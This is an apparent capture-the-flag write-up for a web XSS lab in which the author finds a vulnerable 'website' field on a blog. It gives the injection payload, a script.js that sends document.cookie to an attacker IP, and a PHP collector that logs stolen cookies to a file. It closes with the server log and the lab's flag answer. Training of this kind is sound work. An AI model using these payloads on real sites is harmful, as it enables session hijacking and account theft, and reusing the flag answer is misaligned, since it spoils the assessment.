Skills Assessment

We are performing a Web Application Penetration Testing task for a company that hired you, which just released their new Security Blog. In our Web Application Penetration Testing plan, we reached the part where you must test the web application against Cross-Site Scripting vulnerabilities (XSS).

Start the server below, make sure you are connected to the VPN, and access the /assessment directory on the server using the browser:
http://SERVER_IP:PORT/assessment/
Welcome to Security Blog. Announcement of new posts and stories from security fields, with feedback encouraged.

Apply the skills you learned in this module to achieve the following:

    Identify a user-input field that is vulnerable to an XSS vulnerability
    Find a working XSS payload that executes JavaScript code on the target's browser
    Using the Session Hijacking techniques, try to steal the victim's cookies, which should contain the flag

Question 1
What is the value of the 'flag' cookie?

> mkdir /tmp/tmpserver
> cd /tmp/tmpserver
> sudo php -S 0.0.0.0:80

after testing for all the input with :"><script src="http://10.10.17.43/test"></script>
it worked for 'website' input

so i close the php server. still in the /tmp/tmpserver directory
> nano script.js
content:
new Image().src='http://10.10.17.43/index.php?c='+document.cookie
> nano index.php
content :
<?php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
?>

i start the php server again
> sudo php -S 0.0.0.0:80

then i submit this in the vulneranle field : "><script src=http://10.10.17.43/script.js></script> . Which is 'website' field input

so i receive this at the server
[Wed Nov 11 00:16:40 2026] 10.129.234.166:45048 [200]: GET /index.php?c=wordpress_test_cookie=WP%20Cookie%20check;%20wp-settings-time-2=1794352599;%20flag=HTB{cr055_5173_5cr1p71n6_n1nj4}

Answer : HTB{cr055_5173_5cr1p71n6_n1nj4}
